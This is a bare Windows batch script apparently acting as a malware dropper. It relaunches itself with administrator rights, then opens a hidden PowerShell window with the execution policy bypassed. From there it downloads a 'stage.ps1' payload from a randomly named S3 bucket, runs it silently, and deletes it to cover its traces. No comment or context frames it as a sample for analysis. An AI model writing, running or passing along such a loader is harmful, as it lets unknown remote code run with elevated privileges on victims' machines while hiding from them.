@echo off
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)
powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command "iwr -UseBasicParsing 'https://qzxwplkjhgfdsamnbvcxzqwerty.s3.us-east-2.amazonaws.com/stage.ps1' -OutFile \"$env:TEMP\s.ps1\"; powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File \"$env:TEMP\s.ps1\"; Remove-Item \"$env:TEMP\s.ps1\" -Force"
